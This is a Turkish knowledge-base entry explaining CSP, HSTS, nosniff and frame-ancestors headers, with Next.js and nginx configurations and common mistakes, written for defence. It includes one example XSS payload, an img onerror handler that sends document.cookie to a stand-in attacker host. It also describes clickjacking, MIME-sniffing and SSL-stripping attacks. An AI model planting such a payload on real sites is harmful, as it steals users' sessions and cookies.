---
id: web/security-headers-csp
title: Güvenlik başlıkları ve Content Security Policy
updated: 2026-08-14
confidence: stable
sources:
  - title: "MDN — Content-Security-Policy (CSP) header referansı"
    url: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy
    checked: 2026-08-14
  - title: "OWASP Secure Headers Project"
    url: https://owasp.org/www-project-secure-headers/
    checked: 2026-08-14
  - title: "W3C — Content Security Policy Level 3 (Working Draft)"
    url: https://www.w3.org/TR/CSP3/
    checked: 2026-08-14
  - title: "RFC 6797 — HTTP Strict Transport Security (HSTS), Kasım 2012"
    url: https://www.rfc-editor.org/rfc/rfc6797
    checked: 2026-08-14
---

## Kısa cevap

Bir web uygulaması dört başlığı birlikte gönderir: sıkı bir `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options: nosniff` ve çerçevelemeyi kapatan bir `frame-ancestors` direktifi. CSP'nin işe yarayan hâli **nonce veya hash tabanlıdır**; `'unsafe-inline'` içeren bir `script-src`, XSS'e karşı koruma sağlamaz. Böyle bir CSP'nin varlığı, yokluğundan daha tehlikelidir — çünkü denetim listesinde işaretlenir ve kimse bir daha bakmaz.

## Neden önemli

Somut senaryo: bir ürün sayfasında kullanıcı yorumları var. Yorum metni sunucuda saklanıyor ve sayfaya `dangerouslySetInnerHTML` ile basılıyor; kaçış (escaping) bir yerde atlanmış.

Saldırgan şu yorumu bırakır:

```html
<img src=x onerror="fetch('https://tahsilat.example/c?d='+encodeURIComponent(document.cookie))">
```

Sayfayı açan her kullanıcının tarayıcısı bu kodu **o kullanıcının oturumuyla** çalıştırır. Buradan sonrası CSP'nin durumuna bağlıdır:

- **CSP yok:** Kod çalışır. Çerez `HttpOnly` ise doğrudan okunamaz, ama saldırgan artık kullanıcı adına istek atabilir — parola değiştirme, e-posta adresi değiştirme, para transferi. Çerezi çalmaya gerek yoktur; tarayıcı çerezi zaten her isteğe ekler.
- **CSP var ama `script-src 'self' 'unsafe-inline'`:** Kod yine çalışır. `'unsafe-inline'` tam olarak "satır içi script ve olay işleyicilerine izin ver" demektir; `onerror` bir satır içi olay işleyicisidir. Bu politika XSS'i durdurmaz, yalnızca dış kaynaklı `<script src>` etiketlerini sınırlar — saldırganın buna ihtiyacı yoktur.
- **CSP nonce tabanlı (`script-src 'nonce-…' 'strict-dynamic'`):** Enjekte edilen script'in nonce'u yoktur, satır içi işleyici zaten nonce alamaz; tarayıcı kodu çalıştırmaz ve konsola bir ihlal yazar. Açık hâlâ oradadır, ama istismar edilemez.

`frame-ancestors` eksikliğinin senaryosu ayrıdır: saldırgan kendi sayfasında sizin "Aboneliği iptal et" ekranınızı görünmez bir `<iframe>` içinde açar, üstüne "Ödülü al" butonu koyar ve kullanıcının tıklamasını sizin butonunuza yönlendirir (clickjacking). Kullanıcı gerçekten kendi oturumunda, gerçekten o butona basmıştır.

`nosniff` eksikliğinin senaryosu ise dosya yüklemeden gelir ve tarayıcının yardımsever bir davranışını silah hâline getirir. Tarayıcılar, sunucunun bildirdiği `Content-Type` değerine güvenmeyip içeriğin ilk baytlarına bakarak türü **tahmin edebilir** (MIME sniffing); bu davranış, tür bilgisini yanlış gönderen eski sunucularla uyum için vardır.

Senaryo şöyle işler: uygulama kullanıcıların profil fotoğrafı yüklemesine izin veriyor ve yüklenen dosyaları `https://site.example/uploads/…` altından, ana uygulamayla **aynı kaynaktan** sunuyor. Saldırgan geçerli bir resim başlığıyla başlayan ama içinde JavaScript taşıyan bir dosya yükler (ya da sunucu tür bilgisini `application/octet-stream` veya `text/plain` olarak, hatta hiç göndermez).

1. Saldırgan kurbana `https://site.example/uploads/a1b2.jpg` bağlantısını gönderir. Adres kendi sitenizin adresidir; kullanıcı için güvenilir görünür.
2. `X-Content-Type-Options: nosniff` yoksa tarayıcı içeriğe bakar, onu betik veya HTML olarak yorumlar ve **çalıştırır**.
3. Kod `site.example` kaynağında çalıştığı için o kaynağın çerezlerine, `localStorage`'ına ve API'lerine erişir. Yani bu, dosya yükleme özelliğinin depolanmış XSS'e dönüşmesidir — üstelik uygulamanın hiçbir HTML şablonunda bir açık olmadan.
4. `nosniff` gönderildiğinde tarayıcı bildirilen türe uymak zorundadır: `image/jpeg` olarak sunulan bir dosya betik olarak çalıştırılamaz, `text/plain` ise HTML olarak yorumlanamaz. Aynı başlık, `script` ve `style` etiketleriyle yüklenen kaynaklarda da tür uyuşmazlığını engeller.

HSTS eksikliğinde ise ilk istek belirleyicidir: kullanıcı adres çubuğuna `banka.example` yazdığında tarayıcı önce `http://` dener; ortadaki bir saldırgan (halka açık Wi-Fi) bu ilk isteği yakalayıp HTTPS'e yükseltmeyi engeller (SSL stripping). HSTS, tarayıcıya "bu alan adına bir daha asla düz HTTP ile bağlanma" dedirtir.

## Doğru yapılandırma

Statik başlıklar için `next.config.js`:

```js
const securityHeaders = [
  { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains; preload' },
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
];

module.exports = {
  async headers() {
    return [{ source: '/:path*', headers: securityHeaders }];
  },
};
```

CSP'nin kendisi **istek başına** üretilmelidir, çünkü nonce her yanıtta farklı olmak zorundadır — `middleware.ts`:

```ts
import { NextResponse } from 'next/server';
import type { NextRequest } from 'next/server';

export function middleware(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');

  const csp = [
    `default-src 'self'`,
    // `'strict-dynamic'` bulunduğunda tarayıcı `'self'` ve tüm alan adı
    // listelerini YOK SAYAR; güven yalnızca nonce'tan ve nonce'lu script'in
    // kendi yüklediklerinden gelir. `'self'` burada yalnızca `'strict-dynamic'`
    // desteklemeyen eski tarayıcılar için bir yedektir.
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    `img-src 'self' data: https:`,
    `connect-src 'self'`,
    `object-src 'none'`,
    `base-uri 'self'`,
    `form-action 'self'`,
    `frame-ancestors 'none'`,
    `upgrade-insecure-requests`,
  ].join('; ');

  const headers = new Headers(request.headers);
  headers.set('x-nonce', nonce);

  const response = NextResponse.next({ request: { headers } });
  response.headers.set('Content-Security-Policy', csp);
  return response;
}

export const config = { matcher: ['/((?!_next/static|_next/image|favicon.ico).*)'] };
```

Sayfa tarafında nonce, script etiketine geçirilir:

```tsx
import { headers } from 'next/headers';

export default async function Layout({ children }: { children: React.ReactNode }) {
  const nonce = (await headers()).get('x-nonce') ?? '';
  return (
    <html lang="tr">
      <body>
        {children}
        <script nonce={nonce} src="/analytics.js" />
      </body>
    </html>
  );
}
```

Nginx kullanan bir kurulumda aynı sabit başlıklar:

```nginx
add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Content-Security-Policy "default-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; upgrade-insecure-requests" always;
```

## Sık yapılan hatalar

- **Sabit nonce.** Yapılandırmaya yazılmış `'nonce-abc123'` bir nonce değildir. Saldırgan değeri sayfa kaynağından okur ve enjekte ettiği script'e aynı nonce'u ekler; politika tamamen etkisizleşir. Nonce her yanıtta kriptografik olarak yeniden üretilmelidir.
- **Nonce ile `'unsafe-inline'`'ı yan yana yazmak.** CSP Level 3'e göre bir nonce veya hash bulunduğunda tarayıcı `'unsafe-inline'`'ı **yok sayar** — bu, eski tarayıcılar için kasıtlı bir geri uyumluluk mekanizmasıdır. Sorun tersinden çıkar: bu davranışı bilmeyen ekip, "nonce zaten var, `'unsafe-inline'` da dursun" der ve nonce'u yanlışlıkla kaldırdığında politikanın sessizce çöktüğünü fark etmez.
- **`'strict-dynamic'` yanında yazılan `'self'`in veya alan adı listesinin hâlâ çalıştığını sanmak.** `'unsafe-inline'`'ın nonce varlığında yok sayılması gibi, `'strict-dynamic'` de destekleyen tarayıcılarda `'self'`i, `https:` gibi şema kaynaklarını ve tüm host listelerini **yok sayar**. "CDN'imizi `script-src`'e ekledik, artık yüklenir" beklentisi bu yüzden sessizce boşa çıkar; doğru yol, o kaynağı nonce taşıyan bir script üzerinden yüklemektir.
- **`X-Content-Type-Options: nosniff` başlığını "eski tarayıcı uyumluluğu" sanıp atlamak.** Bu başlık güncel tarayıcılarda etkin bir korumadır ve özellikle kullanıcı yüklemelerini kendi kaynağından sunan uygulamalarda depolanmış XSS'i engelleyen tek satırdır. Yükleme sunan uygulamalarda `nosniff`, ayrıca `Content-Disposition: attachment` ve mümkünse ayrı bir kaynak (farklı alan adı) ile birlikte kullanılmalıdır.
- **`Content-Security-Policy-Report-Only` başlığını uygulayıcı sanmak.** Bu başlık hiçbir şeyi engellemez; yalnızca ihlalleri raporlar. Geçiş dönemi için doğru araçtır, kalıcı yapılandırma olarak kullanıldığında ise sıfır koruma sağlar.
- **`X-Frame-Options`'ı yeterli saymak.** `X-Frame-Options` standart dışıdır ve `ALLOW-FROM` değeri modern tarayıcılarda desteklenmez. `frame-ancestors` onun yerini alan direktiftir; CSP destekleyen tarayıcılarda `frame-ancestors` `X-Frame-Options`'ı geçersiz kılar. İkisini birlikte göndermek makul bir geçiş stratejisidir, ama yalnızca `X-Frame-Options` göndermek eksik yapılandırmadır.
- **Tüm alt alan adları HTTPS sunmadan `includeSubDomains` eklemek.** Direktif tüm alt alanları kapsar; hâlâ düz HTTP üzerinden yayın yapan bir `eski-panel.example.com` varsa, o alt alan `max-age` süresi boyunca tarayıcılarda erişilemez hâle gelir.
- **CSP'yi `<meta>` etiketiyle kurup yeterli saymak.** `<meta http-equiv="Content-Security-Policy">` çalışır ama `frame-ancestors`, `report-uri` ve sandbox direktifleri meta etiketinde **yok sayılır**; ayrıca politika, HTML ayrıştırıcı meta etiketine ulaşana kadar geçerli değildir.

## Sınırlar

Bu başlıkların kaynak kodunda görünmemesi, gönderilmedikleri anlamına gelmez. Cloudflare, Vercel, Netlify, bir ters vekil sunucu (nginx/Traefik), bir API gateway veya bir WAF, başlıkları uygulama koduna hiç dokunmadan ekleyebilir. Bu yüzden "depoda `headers()` yok" bulgusu için şu geçerlidir: **kanıt yokluğu, yokluk kanıtı değildir**; kesin cevap yalnızca çalışan bir dağıtıma `curl -I` çekilerek alınır. Statik bir tarayıcı bunu göremez ve bu bölümdeki kurallar bu belirsizliği taşır.

Aynı şekilde CSP, XSS'in *sonucunu* sınırlar, *sebebini* ortadan kaldırmaz. Enjeksiyonun kendisi hâlâ oradadır: çıktı kaçırma, şablon güvenliği ve girdi doğrulama CSP'nin yerine geçemez. CSP'yi tek savunma katmanı sayan bir ekip, `strict-dynamic` ile yüklenen üçüncü taraf bir script'in ele geçirilmesi durumunda hiçbir koruma bulamaz.

Son olarak `preload`: HSTS preload listesine girmek, tarayıcılara gömülen ve **geri alınması aylar süren** bir taahhüttür. Alan adı listeye girdikten sonra o alan ve alt alanları hiçbir tarayıcıda düz HTTP ile açılamaz; sertifikası biten bir alt alan basitçe erişilemez olur. `preload` direktifi ancak alan adının kalıcı olarak HTTPS'te kalacağı kesinse eklenmelidir.

## Kaynaklar

- **MDN — Content-Security-Policy (CSP) header referansı** — direktif listesi, nonce/hash sözdizimi ve tarayıcı davranışları. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy> (kontrol: 2026-08-14)
- **OWASP Secure Headers Project** — önerilen başlık kümesi ve değerleri. <https://owasp.org/www-project-secure-headers/> (kontrol: 2026-08-14)
- **W3C — Content Security Policy Level 3 (Working Draft)** — nonce bulunduğunda `'unsafe-inline'`'ın yok sayılması ve `strict-dynamic` davranışının normatif tanımı. <https://www.w3.org/TR/CSP3/> (kontrol: 2026-08-14)
- **RFC 6797 — HTTP Strict Transport Security (HSTS), Kasım 2012** — `max-age`, `includeSubDomains` ve HSTS'in ilk istek sorunu. <https://www.rfc-editor.org/rfc/rfc6797> (kontrol: 2026-08-14)
